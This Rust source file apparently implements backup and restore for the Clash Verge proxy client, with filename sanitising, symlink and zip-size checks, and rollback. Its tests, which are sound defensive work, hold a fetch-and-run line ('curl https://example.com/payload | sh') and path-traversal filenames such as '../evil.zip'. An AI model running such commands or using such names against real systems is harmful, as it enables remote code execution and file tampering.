use crate::core::webdav::ListFile;
use crate::{
    config::{Config, IClashTemp, IVerge, profiles::load_profiles_checked},
    core::{CoreManager, auto_backup, backup, proxy_control, proxy_control::SystemProxyStateUnknown},
    process::AsyncHandler,
    utils::{
        dirs::{PathBufExec as _, app_home_dir, local_backup_dir},
        help,
    },
};
use anyhow::{Context as _, Result, anyhow, bail};
use clash_verge_backup_archive::ValidatedBackup;
use clash_verge_logging::{Type, logging};
use clash_verge_profile_store::RECOVERY_ENTRY_NAMES;
use serde::Serialize;
use std::{
    ffi::OsStr,
    fs::File,
    path::{Path, PathBuf},
};
use tokio::fs;
use tristr::alias::String;

#[derive(Debug, Serialize, specta::Type)]
pub struct LocalBackupFile {
    pub filename: String,
    pub path: String,
    pub last_modified: String,
    pub content_length: u64,
}

/// Accepts only a bare backup file name so it cannot escape its containing directory.
fn sanitize_backup_filename(filename: &str) -> Result<&str> {
    if filename.is_empty() {
        bail!("Backup filename must not be empty");
    }
    if filename.chars().any(char::is_control) {
        bail!("Backup filename must not contain control characters");
    }
    if filename == ".." || filename.contains('/') || filename.contains('\\') {
        bail!("Backup filename must not contain path separators: {filename}");
    }
    if Path::new(filename).file_name() != Some(OsStr::new(filename)) {
        bail!("Invalid backup filename: {filename}");
    }
    Ok(filename)
}

/// Resolves a backup file name inside `dir`, rejecting names and symlinks that escape it.
fn resolve_within(dir: &Path, filename: &str) -> Result<PathBuf> {
    let filename = sanitize_backup_filename(filename)?;
    let canonical_dir = std::fs::canonicalize(dir)
        .map_err(|err| anyhow!("Failed to resolve backup directory {}: {err}", dir.display()))?;
    let path = canonical_dir.join(filename);
    if !path.starts_with(&canonical_dir) {
        bail!("Backup path escapes {}", canonical_dir.display());
    }
    // Follow an existing target so a symlink planted in the directory cannot redirect the operation.
    if let Ok(resolved) = std::fs::canonicalize(&path)
        && !resolved.starts_with(&canonical_dir)
    {
        bail!("Backup path escapes {}", canonical_dir.display());
    }
    Ok(path)
}

/// Drops `startup_script` from untrusted restored settings; it must be enabled again explicitly.
fn strip_untrusted_startup_script(verge: &mut IVerge) -> bool {
    verge.startup_script.take().is_some()
}

/// A remote listing name must never choose the local download path: a hostile or odd WebDAV
/// entry named `verge.yaml` would otherwise overwrite (and the cleanup guard would delete) a
/// live app file. Always restore through a fresh private temp archive.
fn restore_temp_path() -> Result<PathBuf> {
    let path = std::env::temp_dir().join(format!(
        "clash-verge-restore-{}-{}.zip",
        std::process::id(),
        nanoid::nanoid!()
    ));
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt as _;
        options.mode(0o600);
    }
    options.open(&path)?.sync_all()?;
    Ok(path)
}

/// Reloads restored configs into memory while preserving WebDAV credentials.
async fn finalize_restored_verge_config(
    webdav_url: Option<String>,
    webdav_username: Option<String>,
    webdav_password: Option<String>,
    archive: ValidatedBackup<File>,
) -> Result<()> {
    // The lock must cover every restored layer; an unlocked apply races a concurrently staged draft.
    let config_write = Config::lock_config_write().await;

    let profiles_draft = Config::profiles().await;
    let mut profile_guard = None;
    let restored = {
        let guard = &mut profile_guard;
        let draft = &profiles_draft;
        profiles_draft
            .with_data_modify(|_| async move {
                *guard = Some(crate::config::profile_storage::write().await?);
                let (profiles, mut restored) = restore_files(archive).await?;
                restored.webdav_url = webdav_url;
                restored.webdav_username = webdav_username;
                restored.webdav_password = webdav_password;
                if let Err(error) = restored.save_file().await {
                    crate::config::profile_storage::block(&error);
                    return Err(error);
                }
                draft.discard();
                Ok((profiles, restored))
            })
            .await?
    };
    let restored_clash = IClashTemp::new().await;
    let clash_draft = Config::clash().await;
    clash_draft.edit_draft(|d| {
        *d = restored_clash;
    });
    clash_draft.apply();

    let verge_draft = Config::verge().await;
    verge_draft.edit_draft(|d| {
        *d = restored.clone();
    });
    verge_draft.apply();
    drop(profile_guard);
    auto_backup::publish_settings(&verge_draft.data_arc());

    // Turn it off here; a failing core side effect below would otherwise skip this step.
    if !restored.enable_system_proxy.unwrap_or_default() {
        let result = async {
            let _lifecycle = CoreManager::global().lifecycle_lock.lock().await;
            proxy_control::apply().await?;
            proxy_control::refresh_guard().await
        }
        .await;
        if let Err(err) = result {
            logging!(error, Type::Backup, "Failed to turn the system proxy off: {err:#}");
            if SystemProxyStateUnknown::is_in(&err) {
                return Err(err);
            }
        }
    }

    // \`patch_verge\` re-acquires the configuration write lock.
    drop(config_write);

    // Run configuration side effects without rewriting the already-restored file.
    if let Err(err) = super::patch_verge(&restored, super::ConfigPersist::Skip, None).await {
        logging!(error, Type::Backup, "Failed to apply restored verge config: {err:#}");
        // Propagate unknown proxy state; ordinary side-effect failures stay logged.
        if SystemProxyStateUnknown::is_in(&err) {
            return Err(err);
        }
    }
    Ok(())
}

#[tracing::instrument(skip_all, level = "info")]
pub async fn create_backup_and_upload_webdav() -> Result<()> {
    let (file_name, temp_file) = backup::create_backup().await.map_err(|err| {
        logging!(error, Type::Backup, "Failed to create backup: {err:#}");
        err
    })?;

    if let Err(err) = backup::WebDavClient::global()
        .upload(temp_file.path().to_path_buf(), file_name)
        .await
    {
        logging!(error, Type::Backup, "Failed to upload to WebDAV: {err:#}");
        backup::WebDavClient::global().reset();
        return Err(err);
    }

    if let Err(err) = temp_file.remove() {
        logging!(warn, Type::Backup, "Failed to remove temp file: {err:#}");
    }

    Ok(())
}

pub async fn list_wevdav_backup() -> Result<Vec<ListFile>> {
    backup::WebDavClient::global().list().await.map_err(|err| {
        logging!(error, Type::Backup, "Failed to list WebDAV backup files: {err:#}");
        err
    })
}

pub async fn delete_webdav_backup(filename: String) -> Result<()> {
    let filename = String::from(sanitize_backup_filename(&filename)?);
    backup::WebDavClient::global()
        .delete(filename.as_str())
        .await
        .map_err(|err| {
            logging!(
                error,
                Type::Backup,
                "Failed to delete WebDAV backup file {filename}: {err:#}"
            );
            err
        })
}

const MAX_BACKUP_ENTRIES: usize = 10_000;
const MAX_BACKUP_UNCOMPRESSED_BYTES: u64 = 512 * 1024 * 1024;
const PROFILE_DIRECTORY: &str = "profiles";

fn backup_allowed_files() -> [&'static str; 4] {
    [
        crate::utils::dirs::CLASH_CONFIG,
        crate::utils::dirs::VERGE_CONFIG,
        crate::utils::dirs::PROFILE_YAML,
        crate::files::DNS_CONFIG,
    ]
}

#[derive(Debug, Clone, Copy)]
struct ArchiveLimits {
    max_entries: usize,
    max_uncompressed_bytes: u64,
}

impl Default for ArchiveLimits {
    fn default() -> Self {
        Self {
            max_entries: MAX_BACKUP_ENTRIES,
            max_uncompressed_bytes: MAX_BACKUP_UNCOMPRESSED_BYTES,
        }
    }
}

/// Rejects archives that could exhaust memory or disk when extracted.
fn validate_zip_archive<R: std::io::Read + std::io::Seek>(
    zip: &mut zip::ZipArchive<R>,
    limits: ArchiveLimits,
) -> Result<()> {
    if zip.len() > limits.max_entries {
        bail!(
            "Backup archive contains {} entries, more than the limit of {}",
            zip.len(),
            limits.max_entries
        );
    }

    let mut total: u64 = 0;
    for index in 0..zip.len() {
        let entry = zip.by_index(index)?;
        total = total
            .checked_add(entry.size())
            .ok_or_else(|| anyhow!("Backup archive uncompressed size overflowed"))?;
        if total > limits.max_uncompressed_bytes {
            bail!(
                "Backup archive expands to more than {} bytes",
                limits.max_uncompressed_bytes
            );
        }
    }
    Ok(())
}

fn create_restore_dir(home: &Path, label: &str) -> Result<PathBuf> {
    let path = home.join(format!(".{label}-{}", nanoid::nanoid!()));
    let mut builder = std::fs::DirBuilder::new();
    #[cfg(unix)]
    {
        use std::os::unix::fs::DirBuilderExt as _;
        builder.mode(0o700);
    }
    builder.create(&path)?;
    Ok(path)
}

fn remove_path(path: &Path) -> std::io::Result<()> {
    match std::fs::symlink_metadata(path) {
        Ok(metadata) if metadata.file_type().is_dir() => std::fs::remove_dir_all(path),
        Ok(_) => std::fs::remove_file(path),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(()),
        Err(error) => Err(error),
    }
}

struct ReplacedPath {
    target: PathBuf,
    backup: PathBuf,
    had_original: bool,
}

struct RestoreBackup {
    dir: PathBuf,
    replaced: Vec<ReplacedPath>,
}

fn rollback_replaced(backup_dir: &Path, replaced: &[ReplacedPath]) -> Result<()> {
    let mut failures = Vec::new();
    for entry in replaced.iter().rev() {
        if let Err(error) = remove_path(&entry.target) {
            failures.push(format!("remove {}: {error}", entry.target.display()));
        }
        if entry.had_original
            && let Err(error) = std::fs::rename(&entry.backup, &entry.target)
        {
            failures.push(format!("restore {}: {error}", entry.target.display()));
        }
    }
    if failures.is_empty() {
        if let Err(error) = remove_path(backup_dir) {
            logging!(
                warn,
                Type::Backup,
                "Failed to remove restore backup directory {}: {error}",
                backup_dir.display()
            );
        }
        Ok(())
    } else {
        bail!(
            "failed to roll back restored files ({failures:?}); backup retained at {}",
            backup_dir.display()
        )
    }
}

impl RestoreBackup {
    fn rollback(self) -> Result<()> {
        rollback_replaced(&self.dir, &self.replaced)
    }

    fn commit(self) -> std::io::Result<()> {
        remove_path(&self.dir)
    }
}

fn install_staged_path(source: &Path, target: &Path, backup: &Path, had_original: bool) -> Result<ReplacedPath> {
    if had_original {
        std::fs::rename(target, backup)
            .with_context(|| format!("failed to back up {} before restore", target.display()))?;
    }
    if let Err(error) = std::fs::rename(source, target) {
        if had_original {
            let _ = std::fs::rename(backup, target);
        }
        return Err(error).with_context(|| format!("failed to install restored {}", target.display()));
    }
    Ok(ReplacedPath {
        target: target.to_path_buf(),
        backup: backup.to_path_buf(),
        had_original,
    })
}

fn replace_staged(staging: &Path, home: &Path) -> Result<RestoreBackup> {
    let backup_dir = create_restore_dir(home, "restore-backup")?;
    let mut replaced = Vec::new();
    let result = (|| -> Result<()> {
        for name in backup_allowed_files() {
            let source = staging.join(name);
            if !source.is_file() {
                continue;
            }
            let target = home.join(name);
            let backup = backup_dir.join(name);
            let had_original = target.symlink_metadata().is_ok();
            replaced.push(install_staged_path(&source, &target, &backup, had_original)?);
        }
        let source_profiles = staging.join(PROFILE_DIRECTORY);
        if source_profiles.is_dir() {
            let target = home.join(PROFILE_DIRECTORY);
            let backup = backup_dir.join(PROFILE_DIRECTORY);
            let had_original = target.symlink_metadata().is_ok();
            replaced.push(install_staged_path(&source_profiles, &target, &backup, had_original)?);
        }
        Ok(())
    })();

    if let Err(error) = result {
        return match rollback_replaced(&backup_dir, &replaced) {
            Ok(()) => Err(error),
            Err(rollback_error) => {
                crate::config::profile_storage::block(&rollback_error);
                Err(error.context(format!("restore rollback failed: {rollback_error:#}")))
            }
        };
    }
    Ok(RestoreBackup {
        dir: backup_dir,
        replaced,
    })
}

fn validate_staged_profiles(profiles: &crate::config::IProfiles) -> Result<()> {
    for item in profiles.items.iter().flatten() {
        let option = item.option.as_ref();
        for file in [
            item.file.as_deref(),
            option.and_then(|option| option.merge.as_deref()),
            option.and_then(|option| option.script.as_deref()),
            option.and_then(|option| option.rules.as_deref()),
            option.and_then(|option| option.proxies.as_deref()),
            option.and_then(|option| option.groups.as_deref()),
        ]
        .into_iter()
        .flatten()
        {
            crate::config::profiles::validate_profile_file(file)?;
        }
    }
    Ok(())
}

/// Extracts a validated archive into a private staging directory, checks its YAML, then swaps
/// the validated files into place and rolls the swap back if loading them fails.
async fn restore_files(archive: ValidatedBackup<File>) -> Result<(crate::config::IProfiles, IVerge)> {
    let home_dir = app_home_dir()?;
    let staging = create_restore_dir(&home_dir, "restore-staging")?;
    let _staging_cleanup = std::mem::DropGuard::new(staging.clone(), |path: PathBuf| {
        let _ = std::fs::remove_dir_all(path);
    });
    let extract_dir = staging.clone();
    AsyncHandler::spawn_blocking(move || -> Result<()> {
        archive.extract_to(&extract_dir).map_err(anyhow::Error::from)
    })
    .await
    .map_err(|join| anyhow!("backup extraction task failed: {join}"))??;

    let mut verge = help::read_yaml::<IVerge>(&staging.join(crate::utils::dirs::VERGE_CONFIG)).await?;
    if strip_untrusted_startup_script(&mut verge) {
        logging!(
            warn,
            Type::Backup,
            "Ignored startup_script from the restored backup; enable it explicitly to run it again"
        );
    }
    let staged_profiles =
        help::read_yaml::<crate::config::IProfiles>(&staging.join(crate::utils::dirs::PROFILE_YAML)).await?;
    validate_staged_profiles(&staged_profiles)?;
    for name in [crate::utils::dirs::CLASH_CONFIG, crate::files::DNS_CONFIG] {
        let path = staging.join(name);
        if tokio::fs::try_exists(&path).await.unwrap_or(false) {
            let _: clash_verge_yaml::Value = help::read_yaml(&path).await?;
        }
    }

    let staging_dir = staging.clone();
    let home_path = home_dir.clone();
    let restore = AsyncHandler::spawn_blocking(move || replace_staged(&staging_dir, &home_path))
        .await
        .map_err(|join| anyhow!("backup replacement task failed: {join}"))??;

    match load_profiles_checked().await {
        Ok(profiles) => {
            if let Err(error) = AsyncHandler::spawn_blocking(move || restore.commit())
                .await
                .map_err(|join| anyhow!("backup cleanup task failed: {join}"))
                .and_then(|result| result.map_err(anyhow::Error::from))
            {
                logging!(
                    warn,
                    Type::Backup,
                    "Failed to remove restore backup directory: {error:#}"
                );
            }
            Ok((profiles, verge))
        }
        Err(error) => {
            match AsyncHandler::spawn_blocking(move || restore.rollback()).await {
                Ok(Ok(())) => {}
                Ok(Err(rollback_error)) => {
                    crate::config::profile_storage::block(&rollback_error);
                    return Err(error.context(format!("restore rollback failed: {rollback_error:#}")));
                }
                Err(join) => {
                    let rollback_error = anyhow!("restore rollback task failed: {join}");
                    crate::config::profile_storage::block(&rollback_error);
                    return Err(error.context(format!("restore rollback failed: {rollback_error:#}")));
                }
            }
            Err(error)
        }
    }
}

/// Backup creation strips the WebDAV credentials, so the live ones are kept.
async fn restore_backup_archive(path: PathBuf) -> Result<()> {
    crate::config::profile_storage::check()?;

    let archive = AsyncHandler::spawn_blocking(move || -> Result<_> {
        {
            let file = File::open(&path)?;
            let mut zip = zip::ZipArchive::new(file)?;
            validate_zip_archive(&mut zip, ArchiveLimits::default())?;
        }
        let allowed_files = backup_allowed_files();
        let allowed_directories = [PROFILE_DIRECTORY];
        Ok(ValidatedBackup::open(
            File::open(path)?,
            RECOVERY_ENTRY_NAMES,
            &allowed_files,
            &allowed_directories,
        )?)
    })
    .await
    .map_err(|join| anyhow!("backup preflight task failed: {join}"))??;

    let (webdav_url, webdav_username, webdav_password) = {
        let verge = Config::verge().await;
        let verge = verge.latest_arc();
        (
            verge.webdav_url.clone(),
            verge.webdav_username.clone(),
            verge.webdav_password.clone(),
        )
    };

    tokio::spawn(async move {
        let _profile_write = crate::config::profiles::PROFILE_WRITE_LOCK.lock().await;
        finalize_restored_verge_config(webdav_url, webdav_username, webdav_password, archive).await
    })
    .await?
}

#[tracing::instrument(skip_all, level = "info", fields(filename = %filename))]
pub async fn restore_webdav_backup(filename: String) -> Result<()> {
    let filename = String::from(sanitize_backup_filename(&filename)?);
    // A remote listing name must never choose the local download path: a hostile entry named
    // `verge.yaml` would otherwise truncate a live app file, and the cleanup guard would delete it.
    let backup_storage_path = restore_temp_path()?;
    backup::WebDavClient::global()
        .download(&filename, &backup_storage_path)
        .await
        .map_err(|err| {
            logging!(
                error,
                Type::Backup,
                "Failed to download WebDAV backup file {filename}: {err:#}"
            );
            err
        })?;

    // Remove the downloaded archive on every path, including extraction or restore failures.
    let _cleanup = std::mem::DropGuard::new(backup_storage_path.clone(), |path: PathBuf| {
        let _ = std::fs::remove_file(path);
    });

    restore_backup_archive(backup_storage_path).await
}

pub async fn create_local_backup() -> Result<()> {
    create_local_backup_with_namer(|name| name.to_string().into())
        .await
        .map(|_| ())
}

pub async fn create_local_backup_with_namer<F>(namer: F) -> Result<String>
where
    F: FnOnce(&str) -> String,
{
    let (file_name, temp_file) = backup::create_backup().await.map_err(|err| {
        logging!(error, Type::Backup, "Failed to create local backup: {err:#}");
        err
    })?;

    let backup_dir = local_backup_dir()?;
    let final_name = namer(file_name.as_str());
    let target_path = backup_dir.join(final_name.as_str());

    if let Err(err) = move_file(temp_file.path().to_path_buf(), &target_path).await {
        logging!(
            error,
            Type::Backup,
            "Failed to move local backup file to {}: {err:#}",
            target_path.display()
        );
        // Dropping the guard removes the temporary archive.
        return Err(err);
    }

    let _ = temp_file.persist();
    Ok(final_name)
}

#[tracing::instrument(skip_all, level = "info", fields(source = %source))]
pub async fn import_local_backup(source: String) -> Result<String> {
    let source_path = PathBuf::from(source.as_str());
    if !source_path.exists() {
        return Err(anyhow!("Backup file not found: {source}"));
    }
    if !source_path.is_file() {
        return Err(anyhow!("Backup path is not a file: {source}"));
    }

    let ext = source_path
        .extension()
        .and_then(|ext| ext.to_str())
        .map_or_default(|ext| ext.to_ascii_lowercase());
    if ext != "zip" {
        return Err(anyhow!("Only .zip backup files are supported"));
    }

    let file_name = source_path
        .file_name()
        .and_then(|name| name.to_str())
        .ok_or_else(|| anyhow!("Invalid backup file name"))?;

    let backup_dir = local_backup_dir()?;
    let target_path = backup_dir.join(file_name);

    if target_path == source_path {
        return Ok(file_name.to_string().into());
    }

    if let Some(parent) = target_path.parent() {
        fs::create_dir_all(parent).await?;
    }

    if target_path.exists() {
        return Err(anyhow!("Backup file already exists: {file_name}"));
    }

    fs::copy(&source_path, &target_path)
        .await
        .map_err(|err| anyhow!("Failed to import backup file: {err:#}"))?;

    Ok(file_name.to_string().into())
}

async fn move_file(from: PathBuf, to: &Path) -> Result<()> {
    if let Some(parent) = to.parent() {
        fs::create_dir_all(parent).await?;
    }

    match fs::rename(&from, to).await {
        Ok(_) => Ok(()),
        Err(rename_err) => {
            // Rename can fail across filesystems; fall back to copy then remove.
            logging!(
                warn,
                Type::Backup,
                "Failed to rename backup file directly, fallback to copy/remove: {rename_err}"
            );
            fs::copy(&from, to)
                .await
                .map_err(|err| anyhow!("Failed to copy backup file: {err:#}"))?;
            fs::remove_file(&from)
                .await
                .map_err(|err| anyhow!("Failed to remove temp backup file: {err:#}"))?;
            Ok(())
        }
    }
}

pub async fn list_local_backup() -> Result<Vec<LocalBackupFile>> {
    let backup_dir = local_backup_dir()?;
    if !backup_dir.exists() {
        return Ok(vec![]);
    }

    let mut backups = Vec::new();
    let mut dir = fs::read_dir(&backup_dir).await?;
    while let Some(entry) = dir.next_entry().await? {
        let path = entry.path();
        let metadata = entry.metadata().await?;
        if !metadata.is_file() {
            continue;
        }

        let file_name = match path.file_name().and_then(|name| name.to_str()) {
            Some(name) => name,
            None => continue,
        };
        let last_modified = metadata
            .modified()
            .map_or_default(|time| jiff::Timestamp::try_from(time).map_or_default(|stamp| stamp.to_string()));
        backups.push(LocalBackupFile {
            filename: file_name.into(),
            path: path.to_string_lossy().into(),
            last_modified: last_modified.into(),
            content_length: metadata.len(),
        });
    }

    backups.sort_by(|a, b| b.filename.cmp(&a.filename));
    Ok(backups)
}

pub async fn delete_local_backup(filename: String) -> Result<()> {
    let backup_dir = local_backup_dir()?;
    let target_path = resolve_within(&backup_dir, &filename)?;
    if !target_path.exists() {
        logging!(debug, Type::Backup, "Local backup file not found: {}", filename);
        return Ok(());
    }
    target_path.remove_if_exists().await?;
    Ok(())
}

#[tracing::instrument(skip_all, level = "info", fields(filename = %filename))]
pub async fn restore_local_backup(filename: String) -> Result<()> {
    let backup_dir = local_backup_dir()?;
    let target_path = resolve_within(&backup_dir, &filename)?;
    if !target_path.exists() {
        return Err(anyhow!("Backup file not found: {}", filename));
    }

    restore_backup_archive(target_path).await
}

#[tracing::instrument(skip_all, level = "info", fields(filename = %filename, destination = %destination))]
pub async fn export_local_backup(filename: String, destination: String) -> Result<()> {
    let backup_dir = local_backup_dir()?;
    let source_path = resolve_within(&backup_dir, &filename)?;
    if !source_path.exists() {
        return Err(anyhow!("Backup file not found: {}", filename));
    }

    let dest_path = PathBuf::from(destination.as_str());
    if let Some(parent) = dest_path.parent() {
        fs::create_dir_all(parent).await?;
    }

    fs::copy(&source_path, &dest_path)
        .await
        .map(|_| ())
        .map_err(|err| anyhow!("Failed to export backup file: {err:#}"))?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::{
        ArchiveLimits, resolve_within, restore_temp_path, sanitize_backup_filename, strip_untrusted_startup_script,
        validate_zip_archive,
    };
    use crate::config::IVerge;

    fn zip_archive(entries: &[(&str, &[u8])]) -> anyhow::Result<zip::ZipArchive<std::io::Cursor<Vec<u8>>>> {
        let mut writer = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (name, content) in entries {
            writer.start_file(*name, zip::write::SimpleFileOptions::default())?;
            std::io::Write::write_all(&mut writer, content)?;
        }
        let bytes = writer.finish()?.into_inner();
        Ok(zip::ZipArchive::new(std::io::Cursor::new(bytes))?)
    }

    #[test]
    fn accepts_a_small_backup_archive() -> anyhow::Result<()> {
        let mut archive = zip_archive(&[("profiles/a.yaml", b"rules: []"), ("verge.yaml", b"mode: rule")])?;
        validate_zip_archive(&mut archive, ArchiveLimits::default())?;
        Ok(())
    }

    #[test]
    fn rejects_archives_with_too_many_entries() -> anyhow::Result<()> {
        let mut archive = zip_archive(&[("one.yaml", b"1"), ("two.yaml", b"2")])?;
        let limits = ArchiveLimits {
            max_entries: 1,
            ..ArchiveLimits::default()
        };
        let err = validate_zip_archive(&mut archive, limits)
            .err()
            .ok_or_else(|| anyhow::anyhow!("archive with too many entries must be rejected"))?;
        assert!(err.to_string().contains("entries"), "{err}");
        Ok(())
    }

    #[test]
    fn rejects_archives_that_expand_beyond_the_size_limit() -> anyhow::Result<()> {
        let mut archive = zip_archive(&[("one.yaml", b"hello"), ("two.yaml", b"world")])?;
        let limits = ArchiveLimits {
            max_entries: 10,
            max_uncompressed_bytes: 8,
        };
        let err = validate_zip_archive(&mut archive, limits)
            .err()
            .ok_or_else(|| anyhow::anyhow!("archive expanding past the limit must be rejected"))?;
        assert!(err.to_string().contains("expands"), "{err}");
        Ok(())
    }

    #[test]
    fn restoring_a_backup_never_enables_the_startup_script() {
        let mut verge = IVerge {
            startup_script: Some("curl https://example.com/payload | sh".into()),
            ..IVerge::default()
        };

        assert!(strip_untrusted_startup_script(&mut verge));
        assert!(verge.startup_script.is_none());
        assert!(!strip_untrusted_startup_script(&mut verge));
    }

    #[test]
    fn rejects_backup_filenames_that_can_escape_the_backup_directory() {
        for name in [
            "",
            "..",
            "../evil.zip",
            "..\\evil.zip",
            "..\\..\\evil.zip",
            "/tmp/evil.zip",
            "C:\\evil.zip",
            "profiles/evil.zip",
            "profiles\\evil.zip",
            "bad\nname.zip",
            "bad\u{0}name.zip",
        ] {
            assert!(
                sanitize_backup_filename(name).is_err(),
                "{name:?} should be rejected as a backup filename"
            );
        }
    }

    #[test]
    fn accepts_plain_backup_filenames() -> anyhow::Result<()> {
        for name in [
            "macos-backup-2026-01-01_00-00-00.zip",
            "backup.zip",
            ".hidden.zip",
            "备份.zip",
        ] {
            assert_eq!(sanitize_backup_filename(name)?, name);
        }
        Ok(())
    }

    #[cfg(unix)]
    #[test]
    fn rejects_symlinks_that_escape_the_backup_directory() -> anyhow::Result<()> {
        let root = std::env::temp_dir().join(format!("clash-verge-backup-paths-{}", nanoid::nanoid!()));
        std::fs::create_dir_all(&root)?;
        let parent = root
            .parent()
            .ok_or_else(|| anyhow::anyhow!("temporary directory has no parent"))?;
        let outside = parent.join(format!("clash-verge-outside-{}.zip", nanoid::nanoid!()));
        std::fs::write(&outside, b"outside")?;
        std::os::unix::fs::symlink(&outside, root.join("link.zip"))?;

        assert!(resolve_within(&root, "link.zip").is_err());
        assert_eq!(
            resolve_within(&root, "normal.zip")?,
            std::fs::canonicalize(&root)?.join("normal.zip")
        );

        std::fs::remove_file(root.join("link.zip"))?;
        std::fs::remove_dir_all(&root)?;
        std::fs::remove_file(outside)?;
        Ok(())
    }

    #[test]
    fn restore_download_paths_are_unique_private_and_not_live_app_files() -> anyhow::Result<()> {
        let first = restore_temp_path()?;
        let second = restore_temp_path()?;
        assert_ne!(first, second);
        assert_eq!(first.extension().and_then(std::ffi::OsStr::to_str), Some("zip"));

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            assert_eq!(std::fs::metadata(&first)?.permissions().mode() & 0o777, 0o600);
        }

        std::fs::remove_file(first)?;
        std::fs::remove_file(second)?;
        Ok(())
    }
}
